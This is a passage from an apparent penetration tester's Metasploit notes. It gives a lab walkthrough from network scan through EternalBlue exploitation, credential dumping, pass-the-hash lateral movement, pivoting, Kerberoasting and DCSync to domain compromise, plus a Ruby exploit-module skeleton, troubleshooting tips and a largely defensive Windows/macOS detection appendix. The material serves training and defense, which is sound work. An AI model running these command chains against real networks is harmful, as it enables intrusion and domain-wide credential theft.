# New workspace, new database
msf6 > workspace -a lab-e2e
msf6 > workspace lab-e2e
msf6 > db_nmap -sV -Pn 10.10.10.0/24
msf6 > hosts
msf6 > services

# Findings:
#   10.10.10.40 — Windows 7, SMB 445, RDP 3389
#   10.10.10.20 — Windows 2012, HTTP 8080 (Tomcat), SMB 445
#   10.10.10.10 — Windows 2016, SMB 445, LDAP 389, Kerberos 88 (DC)

# Enumerate SMB on both workstations
msf6 > use auxiliary/scanner/smb/smb_version
msf6 auxiliary(scanner/smb/smb_version) > set RHOSTS 10.10.10.40,10.10.10.20
msf6 auxiliary(scanner/smb/smb_version) > run
msf6 > use auxiliary/scanner/smb/smb_ms17_010
msf6 auxiliary(scanner/smb/smb_ms17_010) > set RHOSTS 10.10.10.40,10.10.10.20
msf6 auxiliary(scanner/smb/smb_ms17_010) > run
[+] 10.10.10.40:445 - Host is likely VULNERABLE to MS17-010!

PHASE 2 — INITIAL ACCESS (15 minutes)
--------------------------------------
# EternalBlue on the vulnerable workstation
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(ms17_010_eternalblue) > set RHOSTS 10.10.10.40
msf6 exploit(ms17_010_eternalblue) > set PAYLOAD windows/x64/meterpreter/reverse_https
msf6 exploit(ms17_010_eternalblue) > set LHOST 10.10.14.5
msf6 exploit(ms17_010_eternalblue) > set LPORT 443
msf6 exploit(ms17_010_eternalblue) > exploit
[*] Meterpreter session 1 opened
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

# Migrate, then enumerate the network from the inside
meterpreter > migrate -N explorer.exe
meterpreter > ipconfig
# 10.10.10.40 AND 192.168.56.10 — a second subnet exists.
meterpreter > route
meterpreter > arp
# 192.168.56.20 is live on the internal network.

PHASE 3 — CREDENTIAL HARVEST (20 minutes)
------------------------------------------
meterpreter > load kiwi
meterpreter > creds_all
# Found: CORP\harry (NTLM hash), CORP\svc_backup (NTLM hash)
meterpreter > hashdump
meterpreter > lsa_dump_secrets

# One credential is a local admin. The other is a service account.
# Check what the service account can do:
msf6 > use auxiliary/scanner/smb/smb_login
msf6 auxiliary(scanner/smb/smb_login) > set RHOSTS 10.10.10.20
msf6 auxiliary(scanner/smb/smb_login) > set SMBUser svc_backup
msf6 auxiliary(scanner/smb/smb_login) > set SMBPass aad3b435b51404eeaad3b435b51404ee:<NT_HASH>
msf6 auxiliary(scanner/smb/smb_login) > run
[+] 10.10.10.20:445 - Login Successful: CORP\svc_backup

PHASE 4 — LATERAL MOVEMENT (15 minutes)
----------------------------------------
# psexec into the second workstation with the harvested credential
msf6 > use exploit/windows/smb/psexec
msf6 exploit(windows/smb/psexec) > set RHOSTS 10.10.10.20
msf6 exploit(windows/smb/psexec) > set SMBDomain CORP
msf6 exploit(windows/smb/psexec) > set SMBUser svc_backup
msf6 exploit(windows/smb/psexec) > set SMBPass aad3b435b51404eeaad3b435b51404ee:<NT_HASH>
msf6 exploit(windows/smb/psexec) > set PAYLOAD windows/x64/meterpreter/reverse_https
msf6 exploit(windows/smb/psexec) > set LHOST 10.10.14.5
msf6 exploit(windows/smb/psexec) > set LPORT 443
msf6 exploit(windows/smb/psexec) > exploit
[*] Meterpreter session 2 opened

# Pivot: route the internal subnet through session 2
meterpreter > run autoroute -s 192.168.56.0/24
meterpreter > background
msf6 > route print
msf6 > use auxiliary/server/socks_proxy
msf6 auxiliary(server/socks_proxy) > set SRVPORT 9050
msf6 auxiliary(server/socks_proxy) > run -j

# Scan the internal network through the pivot
msf6 > use auxiliary/scanner/portscan/tcp
msf6 auxiliary(scanner/portscan/tcp) > set RHOSTS 192.168.56.0/24
msf6 auxiliary(scanner/portscan/tcp) > set PORTS 445,3389,5985
msf6 auxiliary(scanner/portscan/tcp) > run
[+] 192.168.56.20:445 - TCP OPEN

PHASE 5 — PRIVILEGE ESCALATION TO DOMAIN ADMIN (30 minutes)
------------------------------------------------------------
# Kerberoast from session 2 (I am a domain user there)
msf6 > use auxiliary/gather/kerberoast
msf6 auxiliary(gather/kerberoast) > set RHOSTS 10.10.10.10
msf6 auxiliary(gather/kerberoast) > set DOMAIN CORP
msf6 auxiliary(gather/kerberoast) > set USERNAME svc_backup
msf6 auxiliary(gather/kerberoast) > set PASSWORD <plaintext_from_GPP>
msf6 auxiliary(gather/kerberoast) > run
[*] Found kerberoastable account: svc_sql
# Crack it offline, get the plaintext, log in as svc_sql.

# svc_sql is a domain admin (I checked with bloodhound-style
# enumeration — see the AD section). One more psexec, this time
# to the domain controller:
msf6 > use exploit/windows/smb/psexec
msf6 exploit(windows/smb/psexec) > set RHOSTS 10.10.10.10
msf6 exploit(windows/smb/psexec) > set SMBDomain CORP
msf6 exploit(windows/smb/psexec) > set SMBUser svc_sql
msf6 exploit(windows/smb/psexec) > set SMBPass <cracked_password>
msf6 exploit(windows/smb/psexec) > set PAYLOAD windows/x64/meterpreter/reverse_https
msf6 exploit(windows/smb/psexec) > set LHOST 10.10.14.5
msf6 exploit(windows/smb/psexec) > set LPORT 443
msf6 exploit(windows/smb/psexec) > exploit
[*] Meterpreter session 3 opened
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
meterpreter > sysinfo
Computer : DC01
# I am on the domain controller, as SYSTEM.

PHASE 6 — DOMAIN COMPROMISE (10 minutes)
-----------------------------------------
meterpreter > load kiwi
meterpreter > dcsync_ntlm krbtgt
meterpreter > dcsync_ntlm Administrator
meterpreter > creds_all
# Full domain compromise. Save everything to the database and
# export it immediately:
meterpreter > background
msf6 > creds
msf6 > loot
msf6 > db_export -f xml /tmp/lab-e2e-final.xml

PHASE 7 — CLEANUP (10 minutes)
--------------------------------
msf6 > sessions -K
msf6 > jobs -K
msf6 > route flush
msf6 > workspace -d lab-e2e
# The engagement is over. The database export is the record.
```

Total lab time: about 2 hours from first scan to domain admin. The longest phase is recon, not exploitation — and that is how it should be. A rushed recon produces a wrong target, a crashed service, or a missed credential.

## 32. OPSEC and detection: what the defender sees

Every action in this file leaves traces. A good tester knows what they are, minimises them, and reports them honestly. This section is what I tell the client to look for — it is also how I check my own work.

```
What each technique leaves behind:

EternalBlue / MS08-067
  - SMB connections to port 445 from my IP
  - Crash or restart of the target service (if the exploit fails)
  - Event ID 4625 (failed logon) if the exploit tries credentials
  - The Meterpreter process in memory, visible to EDR

psexec
  - A service created on the target (Service Control Manager
    Event ID 7045, service name is random by default)
  - The payload binary in C:\Windows\ (the service binary)
  - SMB connections from the host I ran it from

Meterpreter in memory
  - A thread inside a legitimate process (explorer.exe, svchost.exe)
  - Network connections to my handler IP
  - Registry writes for persistence modules
  - Event ID 4688 (process creation) for every child process

Kerberoasting
  - A TGS request for every service account in the domain
    (Event ID 4769 on the DC, ticket encryption type RC4)
  - A burst of ticket requests from one user in a short window
    is the clearest detection signal in this file

DCSync
  - Directory replication requests from a host that is not a DC
    (Event ID 4662 on the DC, with the replication GUID)
  - This is the single most detectable action in this file.
    A defender who monitors 4662 will see it immediately.

Web delivery
  - An HTTP request to my server from the target
  - A PowerShell process with a long, encoded command line
    (Event ID 4688 with the full command line, if enabled)
  - No file on disk — but the command line is the evidence

Persistence (persistence_exe)
  - A Registry Run key, or a scheduled task, pointing at my binary
  - The binary itself, in the user's AppData folder
  - A new process starting at every logon
```

How I reduce the noise:

```
- One session per host. Ten sessions on one host is ten beacons.
- Migrate early, migrate once. Every migration is a new process
  injection event.
- Use HTTPS transport on 443. It is the only transport that blends
  with normal traffic.
- Do not run hashdump and creds_all and lsa_dump_sam in one minute.
  Space the collection out. A burst of credential access from one
  process is the trigger most EDRs are built to catch.
- Clear logs only with permission, and say so in the report.
  clearev destroys evidence the client needs for incident response.
  I run it only when the scope document explicitly allows it, and
  I record that I ran it.
- Kill sessions and jobs at the end of every day. A session that
  beacons overnight from a client network is an incident, not a
  test.
```

## 33. Writing a Metasploit module: a Ruby skeleton

Metasploit modules are Ruby. I do not need to be a Ruby developer to write one — the framework provides the structure, and I fill in the details. This is the skeleton I start from when I find a vulnerability with no public module.

```ruby
##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Exploit::Remote
  Rank = NormalRanking

  include Msf::Exploit::Remote::HttpClient

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'My Custom HTTP Exploit',
        'Description' => 'Exploits a command injection in the /admin endpoint.',
        'Author' => ['Md Esrafil Hossen'],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-0000'],
          ['URL', 'https://example.com/advisory']
        ],
        'Platform' => 'unix',
        'Arch' => ARCH_CMD,
        'Targets' => [['Automatic', {}]],
        'Payload' => { 'BadChars' => "\x00\x0a\x0d" },
        'DisclosureDate' => '2026-01-01',
        'DefaultTarget' => 0
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path', '/']),
        OptString.new('CMD_PARAM', [true, 'The injectable parameter', 'cmd'])
      ]
    )
  end

  def check
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'admin', 'ping')
    )
    return CheckCode::Unknown if res.nil?
    return CheckCode::Vulnerable if res.code == 200 && res.body.include?('pong')
    CheckCode::Safe
  end

  def exploit
    print_status("Sending payload to #{target_uri}")
    send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'admin', 'exec'),
      'vars_post' => { datastore['CMD_PARAM'] => payload.encoded }
    )
  end
end
```

Test it locally before I trust it:

```
# Put the module in my local module path
$ mkdir -p ~/.msf4/modules/exploits/http
$ cp my_custom_exploit.rb ~/.msf4/modules/exploits/http/

# Reload and find it
msf6 > reload_all
msf6 > search my_custom
msf6 > use exploit/http/my_custom_exploit
msf6 exploit(my_custom_exploit) > show options
msf6 exploit(my_custom_exploit) > check
msf6 exploit(my_custom_exploit) > set RHOSTS 192.168.1.10
msf6 exploit(my_custom_exploit) > exploit
```

Module rules I follow:

```
- check() first, always. A module without a check function is a
  module that exploits blind.
- BadChars in the payload definition. The payload must not contain
  bytes the target will strip.
- Rank honestly. A module I have tested twice is not Excellent.
  Rank it Normal until it has been tested on multiple targets.
- DisclosureDate and References are not optional. A module without
  them cannot be verified, and I will not use it in a client
  engagement.
```

## 34. Common failures and fixes

This is the section I read first when something does not work. Every failure below is one I have hit in the lab.

```
Failure: "Exploit completed, but no session was created."
  Cause: The exploit ran, but the payload never called back.
  Fix: 1. Check the handler is running (jobs -l).
       2. Check LHOST is reachable from the target (ping from the
          target, or check the VPN interface).
       3. Check the payload matches the handler exactly.
       4. Check the firewall on the target — Windows Firewall
          blocks the callback on a fresh install.

Failure: "The target is not vulnerable" from check, but I know it is.
  Cause: check() fingerprints the version, and the version string
         does not match.
  Fix: Run the exploit anyway with ForceExploit true:
       msf6 exploit(module) > set ForceExploit true
       msf6 exploit(module) > exploit
       In a lab only. On a client, a failed exploit against a
       patched host is a crash risk.

Failure: EternalBlue crashes the target (blue screen).
  Cause: Wrong target, or the target is already patched and the
         exploit partially ran.
  Fix: Fingerprint first (smb_version), pick the exact target,
       and never run EternalBlue twice on the same host.
       A blue-screened host is an outage I caused.

Failure: "Handler failed to bind to 10.10.14.5:443"
  Cause: Port 443 is already in use, or I do not have permission
         to bind a low port.
  Fix: netstat -tulpn | grep 443 — find what owns the port.
       Run msfconsole as root, or pick a high port (4444).

Failure: Meterpreter session dies after 30 seconds.
  Cause: The exploited process exited (it was a one-shot process,
         or the user logged out).
  Fix: Migrate immediately after landing. This is the single most
       common session-death cause, and migration is the fix.

Failure: "Failed to load extension: kiwi"
  Cause: The session is x86 and the extension is x64, or the
         other way round.
  Fix: Check sysinfo for the architecture. Load the extension
       that matches the session arch. Or start a new session with
       the right arch payload.

Failure: msfvenom output is 0 bytes, or the command hangs.
  Cause: Bad option combination — an encoder that does not support
         the arch, or a format that does not support the payload.
  Fix: Run msfvenom -p <payload> --list-options first. Generate
       without an encoder first, confirm it works, then add the
       encoder.

Failure: "Database not connected" when I run db_nmap.
  Cause: PostgreSQL is not running, or msfdb was never initialised.
  Fix: msfdb init, then service postgresql start, then
       msfconsole and db_status. If it still fails, check that the
       database.yml file exists in ~/.msf4/.

Failure: The SOCKS proxy works, but Nmap through it fails.
  Cause: Nmap sends raw packets. A SOCKS proxy cannot carry them.
  Fix: Use auxiliary scanners (they use the framework's proxy
       support). Or use proxychains with a tool that does not
       need raw sockets. Nmap -sT (connect scan) sometimes works
       through proxychains, -sS never will.

Failure: "Failed to find a suitable target" in a local exploit.
  Cause: The session architecture or the target's patch level
         does not match what the module expects.
  Fix: Run local_exploit_suggester against the session first.
       Pick a module it lists as vulnerable, not one I guessed.
```

## Sources I learned from

- Official Metasploit documentation — Exploit Ranking, Kerberoasting module, database and workspace commands. docs.metasploit.com
- Metasploit Unleashed, OffSec — the full framework course, from msfconsole to post-exploitation. offsec.com/metasploit-unleashed
- HackTricks — Metasploit and Meterpreter reference pages, payload lists, pivoting commands. book.hacktricks.xyz
- SecureDebug — "Metasploit Framework Mastery", msfconsole and Meterpreter command reference.
- InfosecMonkey — Metasploit Cheat Sheet, module paths and command syntax.
- EC-Council — Metasploit Cheat Sheet, exploit ranking and payload reference. cdn.eccouncil.org
- Compass Security — Hacking Tools Cheat Sheet v2.0, Metasploit and Meterpreter quick reference.
- Codelivly — Metasploit Cheat Sheet 6.x, msfvenom options and encoder lists.
- Virtue Security — AV evasion write-up on Meterpreter detection and encoding limits.
- Dudji's Hackbook — Metasploit Encoders, shikata_ga_nai and xor_dynamic behaviour.
- Red Nexus Academy — Metasploit and MSFVenom Deep Dive, payload generation and template injection.
- R-kill-9 Hacking-Notes — Msfvenom reference, payload formats and bad character handling.
- iChetan7 eJPTv2 Notes — Pivoting with autoroute, SOCKS proxy and proxychains setup.
- c4spr0x1a — Meterpreter Tunneling and Port Forwarding, advanced pivoting techniques.
- docs.pwnvader.com — Pivoting and Tunneling reference.
- r3kind1e — Pivoting reference, autoroute and portfwd commands.
- Andras Klein — Active Directory HandBook, Kerberoasting and AS-REP roasting.
- heretek.dev — Active Directory Tools reference, DCSync and golden ticket procedures.
- 1337skills — Kiwi extension reference, credential dumping and DCSync commands.
- InfosecMatter — Script Web Delivery module library, web_delivery target list.
- Medium, Shailendra Singh Sachan — Fileless Malware, in-memory execution techniques.
- UncleSp1d3r — Swiss Army Knife of Exploitation, post-exploitation module reference.
- Cyberhawk Threat Intel — Meterpreter 2026, current detection and evasion notes.
- Cardboard Iguana — Meterpreter grimoire, extension and command reference.
- SecByte — msfconsole reference, database commands and workspace management.
- Rapid7 blog — Metasploit Wrap-Up, 2025-05-22, native Kerberoast module (PR #20175).
- TutorialsCenter — Exploit Modules reference, module ranking and reliability.
- blog.extremehacking.org — Metasploit Databases, db_nmap and db_import workflow.
## Appendix: Operating-system reference — Windows, macOS, Android

This appendix sits after section 34 of the main note. It is reference material plus defense, not another attack walkthrough. One fact drives the whole appendix: `msfconsole` is the same console on every target, but a session is not the same thing on every operating system. The payload family, what the session can reach, how stable it is, and what the defender sees all change with the OS. I keep this appendix next to the main note so that when I read a payload name I know immediately which OS it belongs to, what it can and cannot do there, and — the part that matters most on a real engagement — how a defender spots it and stops it.

A note on scope, stated plainly so nobody mistakes this appendix for a shortcut: it names payload families and describes sessions conceptually. It contains no payload-generation commands, no credential-dumping procedures, no post-exploitation walkthroughs and no exploit walkthroughs. Those live in the main note's lab sections. Everything here is written for two purposes: setting up a legal lab target on each OS, and detecting and blocking Meterpreter-style sessions on each OS. Only test systems you own or have written permission to test.

---

## Part A — Windows

### A.1 Payload families that target Windows — names only

These are the Meterpreter payload families I reach for against Windows targets. I list names only; generation belongs in the main note's payload sections, run against lab targets.

```
windows/meterpreter/reverse_tcp        # 32-bit, reverse TCP transport
windows/x64/meterpreter/reverse_tcp    # 64-bit, reverse TCP transport
windows/meterpreter/reverse_http       # reverse HTTP transport
windows/meterpreter/reverse_https      # reverse HTTPS transport
windows/meterpreter/bind_tcp           # bind TCP transport (target listens)
windows/x64/meterpreter/bind_tcp       # 64-bit bind TCP transport
```

Architecture matters more than most people admit. A 32-bit payload injected into a 64-bit process runs under WoW64 and sees a different view of the filesystem and registry — System32 redirects to SysWOW64, and some tools report the wrong paths. Picking x64 against a 64-bit target is not a preference, it is correctness. The transport matters too: `reverse_tcp` is the lab default because it is direct and easy to read in a packet capture, while `reverse_https` exists because its traffic blends with ordinary web traffic, which is exactly why defenders treat it as the harder case.

### A.2 How a Windows session differs from the others

A Windows Meterpreter session lives inside a process. It does not arrive as a program with a window and a taskbar entry — it runs in memory, in the context of the process it landed in, with that process's token. That single fact explains almost everything about Windows sessions:

- **Privilege follows the process.** A session in a service running as SYSTEM has SYSTEM's reach. A session in a user application has that user's reach. There is no separate "become admin" switch inside the session itself — privilege changes when the session moves to a process with a better token, which is why process migration is a constant theme in Windows work and barely a footnote elsewhere.
- **Stability follows the process.** If the host process exits, crashes, or gets killed, the session dies with it. Long-running services make stable homes; short-lived user applications do not. A session that survives for hours is usually sitting in a service, not in a browser tab.
- **It is fileless by design.** Meterpreter's core runs in memory. On disk there is often nothing to find — no dropped executable, no installer, no Start Menu entry. That is why disk antivirus alone misses it and why the detection section below leans on process, memory and network telemetry instead of file scanning.
- **Windows is where the session is most capable.** The post-exploitation surface is the widest of the three operating systems here: token handling, service control, registry, WMI, scheduled tasks, Active Directory interaction. A Windows session in a domain environment is the one that keeps a defender up at night, because the same operating system that runs the workstations also runs the domain controllers.

Compare that with the other two parts and the contrast is the lesson: macOS sessions are fenced in by TCC and SIP, Android sessions are fenced in by the app sandbox. Windows sessions are fenced in by almost nothing once they hold a good token.

### A.3 Lab setup — Windows as a target

My Windows lab target is a virtual machine, never a physical machine I care about, and never anything on a network I do not control.

- **Target VM:** Windows 10 or Windows 11, installed from a clean ISO, in VMware or VirtualBox. I keep two snapshots: one pristine install, one with the intentionally vulnerable service running. I restore the vulnerable snapshot before every run so each test starts from the same state.
- **Practice targets:** Metasploitable 2 and Metasploitable 3, and the Hack The Box machines Blue and Legacy. Metasploitable 2 is an old Linux image, so for Windows-specific work I use Metasploitable 3's Windows build or a Windows VM with a known-vulnerable service enabled deliberately.
- **Attacker VM:** Kali Linux on the same host-only network as the target. Host-only means the lab cannot reach my home network or the internet — the traffic stays between two virtual machines I own.
- **Network:** host-only adapter on both VMs, static lab addresses (192.168.56.0/24 in my lab). I record the target's address in the database before I do anything else, the same way section 25 of the main note describes.
- **Snapshots and rollback:** I snapshot before the test and restore after it. A lab that I never reset is a lab that drifts, and drifted labs produce results I cannot reproduce.
- **What I never do in the lab:** run a payload against a host I do not own, bridge the lab to a real network, or reuse a lab address on a production network. The lab is sealed or it is not a lab.

---

### A.4 Detecting and blocking Windows sessions — the deep section

This is the section I re-read before every engagement, because it is the defender's half of the same knowledge. A Windows Meterpreter session is hard to see precisely because it is in-memory and in-process, so detection is a stack of weak signals that add up, not one silver bullet.

**Network indicators — what the wire shows**

- **Egress to an unknown external address on an unusual port.** A `reverse_tcp` session holds a persistent outbound TCP connection from a process that has no business holding one — a spooler service, a print service, a background updater talking to an address that is not its vendor's. I look for long-lived outbound connections from unexpected processes first.
- **Beacon-like timing.** A session checks in on a rhythm. In NetFlow or Zeek logs that rhythm shows up as regular, evenly spaced connections of similar size from one host. Users browse in bursts; agents check in on a schedule.
- **HTTPS that is not quite HTTPS.** A `reverse_https` session looks like web traffic until I look closer: a TLS handshake to an address with no hostname, a self-signed certificate, a JA3 fingerprint that matches no known browser, or a connection that never fetches a page. TLS inspection at the egress proxy kills this hiding place outright.
- **What to run on the host itself:**

```
# All established outbound connections with the owning process
netstat -ano | findstr ESTABLISHED

# Same view in PowerShell, with process names
Get-NetTCPConnection -State Established |
  Select-Object LocalAddress, LocalPort, RemoteAddress, RemotePort,
    OwningProcess, @{N='Process';E={(Get-Process -Id $_.OwningProcess).ProcessName}}

# DNS cache — sessions sometimes resolve their controller by name
Get-DnsClientCache | Select-Object Entry, Data
```

- **What to enforce on the network:** default-deny egress at the firewall with an allow-list for known services, TLS inspection at the proxy for hosts that can bear it, and Zeek or Suricata watching for long-lived outbound sessions from server processes. A print spooler has no reason to open an outbound connection to the internet. Block it and see who complains — usually nobody, because it was never legitimate traffic.

**Process and memory indicators — what the host shows**

- **A child process that should not exist.** The classic tell: a service process spawning a command shell or a scripting host. `spoolsv.exe` spawning `cmd.exe`, `svchost.exe` spawning `powershell.exe`, a web server worker spawning a shell — these are the patterns Sysmon was built to catch.
- **Remote thread creation and memory access across processes.** Meterpreter migration and injection show up as `CreateRemoteThread` and `OpenProcess` calls between processes that have no business touching each other. Sysmon Event IDs 8 (CreateRemoteThread) and 10 (ProcessAccess) are the two I watch first, followed by Event ID 7 (image loaded) for unexpected DLLs in a process and Event ID 25 (process tampering).
- **Sysmon configuration I deploy in a lab that pretends to be a real network:**

```xml
<!-- Excerpt: the rules that catch session behaviour, not signatures -->
<Sysmon schemaversion="4.90">
  <EventFiltering>
    <ProcessCreate onmatch="include">
      <CommandLine condition="contains">powershell</CommandLine>
      <CommandLine condition="contains">cmd.exe</CommandLine>
    </ProcessCreate>
    <CreateRemoteThread onmatch="include">
      <TargetImage condition="contains">spoolsv.exe</TargetImage>
      <TargetImage condition="contains">svchost.exe</TargetImage>
    </CreateRemoteThread>
    <NetworkConnect onmatch="exclude">
      <!-- browsers and updaters excluded; everything else reported -->
      <Image condition="is">C:\Program Files\Mozilla Firefox\firefox.exe</Image>
    </NetworkConnect>
  </EventFiltering>
</Sysmon>
```

- **PowerShell logging.** Script Block Logging (Event ID 4104) and Module Logging record the commands that run, including obfuscated ones after de-obfuscation. A session that reaches for PowerShell leaves text in the log even when the network shows nothing.
- **AMSI and Defender.** The Antimalware Scan Interface inspects script content at runtime, which catches what static scanning misses. Keep it enabled and keep Defender's real-time protection on; the day someone disables it "for testing" is the day the lab stops being a lab.

**Blocking and hardening — what stops the session from ever landing**

- **Patch the hole, not the symptom.** The exploits in the main note work against unpatched services — MS17-010, old SMB, unpatched web stacks. A patched host does not care how good the payload is. Patching is unglamorous and it is the entire game.
- **Disable SMBv1 everywhere.** It has no legitimate use left and it is the transport for the oldest, most reliable Windows exploits. `Disable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol` and verify it stays off.
- **Credential Guard and LSA protection.** Credential Guard isolates secrets in a virtualized container so a session that gains SYSTEM still cannot read them directly. LSA protection (`RunAsPPL`) blocks unsigned code from touching the Local Security Authority process. Both are configuration, not products — turn them on.
- **Egress firewalling on the host.** Windows Defender Firewall with outbound rules that allow only known applications to reach the internet. A payload that cannot call home is a payload that dies quietly.
- **Application allowlisting.** WDAC or AppLocker in enforcement mode, so unsigned code cannot run even if it reaches the disk. This is the single most effective control against payload delivery, and the one most often left in audit mode.
- **Attack Surface Reduction rules.** Block Office applications from creating child processes, block credential stealing from LSASS, block process creation from PSExec and WMI commands. These rules target the exact behaviours a Windows session relies on.
- **Least privilege on services.** A service running as NETWORK SERVICE instead of SYSTEM, a web worker in its own application pool identity — every downgrade shrinks what a session inherits when it lands.
- **Audit and alert on the events above.** Sysmon 1, 3, 7, 8, 10 and 25, PowerShell 4104, Security log 4688 (process creation with command line) and 4625 (failed logons). Collect them centrally. An alert nobody reads is a log nobody keeps.

**My Windows detection checklist, in the order I run it on a suspect host**

1. `Get-NetTCPConnection -State Established` — any outbound connection from a process that should not have one?
2. Sysmon 8 and 10 in the last hour — any cross-process injection?
3. Sysmon 1 — any service spawning a shell or scripting host?
4. PowerShell 4104 — any encoded or suspicious script blocks?
5. Defender and AMSI status — still on, or did something turn them off?
6. SMBv1 state and patch level — is the hole that let the session in still open?

If the answer to 1–4 is yes and 5–6 show gaps, I am looking at a live session, not a false positive. Isolate the host from the network first, capture memory second, ask questions third.

---

## Part B — macOS

### B.1 Payload families that target macOS — names only

```
osx/x64/meterpreter/reverse_tcp        # 64-bit, reverse TCP transport
osx/x64/meterpreter/bind_tcp           # 64-bit, bind TCP transport
osx/x64/meterpreter/reverse_https      # 64-bit, reverse HTTPS transport
osx/meterpreter/reverse_tcp            # 32-bit, legacy — effectively retired
```

The 32-bit `osx/meterpreter` family is a museum piece: modern macOS is 64-bit only, and anything 32-bit has not run since Catalina. In practice the macOS payload set is one architecture and three transports, which is the smallest of the three parts in this appendix — and that smallness is itself a signal. The macOS agent is the least developed of the three, which shapes everything in B.2.

### B.2 How a macOS session differs from the others

A macOS Meterpreter session runs in user space, in the context of the user who launched the payload, and it stays there. The differences from Windows are structural, not cosmetic:

- **No SYSTEM equivalent to land in.** macOS has root, but a session does not arrive as root — it arrives as the user. Reaching root needs a separate local privilege escalation, and the operating system fights that climb at every step. On Windows the session often lands in a privileged service; on macOS it lands in a user account and stays there until something else goes wrong.
- **TCC fences the interesting data.** Transparency, Consent, and Control gates access to the camera, microphone, full disk, Downloads, Desktop, and Documents folders. A session without the right TCC grants can read the home folder's top level and almost nothing that matters. TCC grants are stored per application in a protected database the user cannot casually edit, and the agent inherits only what its host application was granted.
- **SIP fences the operating system.** System Integrity Protection prevents modification of system files and directories even by root, and prevents code injection into protected processes. The classic Windows move — migrate into a system process and live there — has no macOS equivalent.
- **Gatekeeper fences delivery.** Code that is not signed and notarized meets resistance at launch: a warning dialog, a blocked launch, a quarantine attribute that marks where the file came from. The agent's problem on macOS starts before the session, at the moment the user is asked whether to run something.
- **Sleep and lock kill stability.** A Mac that sleeps, locks, or closes its lid suspends the session. Laptops move, sleep, and change networks constantly, so macOS sessions are the least stable of the three — a fact I plan around by keeping sessions short and re-establishing them rather than trusting them to persist.
- **The capability gap is real.** The macOS Meterpreter has fewer extensions and fewer post modules than its Windows counterpart. Filesystem, network and core shell access work; the deep Windows-style post-exploitation surface does not exist here. Anyone who expects a macOS session to behave like a Windows session will be disappointed — and a defender who knows this gap knows exactly where to look.

### B.3 Lab setup — macOS as a target

- **Target VM:** macOS in VMware Fusion or UTM, running on Apple hardware — that is the only licensed way to virtualize it, and I stay inside it. I keep a clean snapshot and a vulnerable snapshot, the same discipline as the Windows lab.
- **Practice targets:** a macOS VM with an intentionally vulnerable service enabled deliberately, or a spare Mac that holds nothing I care about. There is no Metasploitable equivalent for macOS, so the lab is one I build myself: a service I control, on a host I own, on a sealed network.
- **Attacker VM:** Kali Linux on the same host-only network. The attacker does not need to be a Mac — `msfconsole` runs on Kali and the payload family is what changes, not the console.
- **Network:** host-only adapter on both VMs, static lab addresses. The Mac's habit of joining known Wi-Fi networks is a lab hazard — I disable Wi-Fi on the target VM so the only network it sees is the host-only one.
- **Snapshots and rollback:** snapshot before the test, restore after. macOS updates itself aggressively, so I disable automatic updates in the lab — an overnight update that patches the vulnerable service turns the next morning's test into a mystery.
- **What I never do in the lab:** test against my daily-use Mac, enable the vulnerable service on a machine with real data, or let the target VM reach the internet. The same sealing rule as Windows, with one addition: a Mac that has my Apple ID signed in is not a lab target under any circumstances.

### B.4 Detecting and blocking macOS sessions — the deep section

macOS detection leans on the operating system's own telemetry, which is richer than most people realize — and on the fact that the agent's constraints (TCC, SIP, Gatekeeper) leave traces when something pushes against them.

**Network indicators — what the wire shows**

- **Outbound connections from unexpected processes.** Same principle as Windows, different tooling. A session holds a persistent outbound connection; on macOS I find it with:

```
# All listening and established sockets with process names
netstat -anv | grep -E 'ESTABLISHED|LISTEN'

# Which process owns each connection
lsof -i -P -n | grep ESTABLISHED

# Per-process network usage, live
nettop -P
```

- **HTTPS that never browses.** A `reverse_https` session holds a TLS connection to an address with no hostname and no page fetches. On a Mac that mostly talks to Apple and a handful of known services, an unknown TLS endpoint stands out fast. A DNS log shows it first: one host resolving one strange name, repeatedly.
- **What to enforce on the network:** an outbound firewall that alerts on new destinations (LuLu is free and does exactly this), DNS logging on the lab router, and a rule that any process other than a browser or a known updater opening an outbound connection gets a second look.

**Process and system indicators — what the host shows**

- **Unified log.** macOS keeps a single structured log, and it records process execution, network events and TCC decisions. The queries I run on a suspect Mac:

```
# Process executions in the last hour
log show --last 1h --predicate 'process == "kernel" AND eventMessage CONTAINS "exec"'

# TCC access decisions — who asked for camera, mic, disk
log show --last 24h --predicate 'subsystem == "com.apple.TCC"'

# Gatekeeper decisions — what was allowed or blocked
log show --last 24h --predicate 'process == "syspolicyd"'
```

- **Endpoint Security telemetry.** The Endpoint Security framework records process execution, file access and network events at kernel level. Tools built on it (including Apple's own `eslogger`) show the same behaviours the Windows section catches with Sysmon: a process spawning a shell, a process touching another process's memory, a new persistence entry appearing.
- **Persistence locations — the defender's checklist.** A session that wants to survive a reboot has to live somewhere, and on macOS the somewhere is a short list I check by hand:

```
# User persistence
ls ~/Library/LaunchAgents/
launchctl list | grep -v apple

# System persistence
ls /Library/LaunchDaemons/ /Library/LaunchAgents/
ls /Library/StartupItems/ 2>/dev/null

# Login items
osascript -e 'tell application "System Events" to get the name of every login item'
```

Anything in those locations that I did not install, or that points at a path I do not recognize, gets investigated before anything else. Legitimate software announces itself; a session's persistence does not.

- **Quarantine attributes.** Files downloaded from the internet carry `com.apple.quarantine`. I check what arrived recently and where it came from:

```
# What has a quarantine flag, and where it came from
xattr -lr ~/Downloads/ 2>/dev/null | grep -A2 quarantine
ls -l@ ~/Downloads/
```

**Blocking and hardening — what stops the session from ever landing**

- **Gatekeeper in enforcement, not warning.** System Settings → Privacy & Security → allow App Store and identified developers only. Never "anywhere". A payload that cannot launch is a payload that never becomes a session.
- **SIP stays on.** Disabling System Integrity Protection for convenience is the macOS equivalent of turning off the firewall to test something — the test ends and the hole stays.
- **TCC grants audited, not accumulated.** System Settings → Privacy & Security → review every application with Full Disk Access, camera, microphone and Files and Folders permissions. Revoke what the user does not recognize. A session inherits only what its host was granted, so a tight TCC list is a small session.
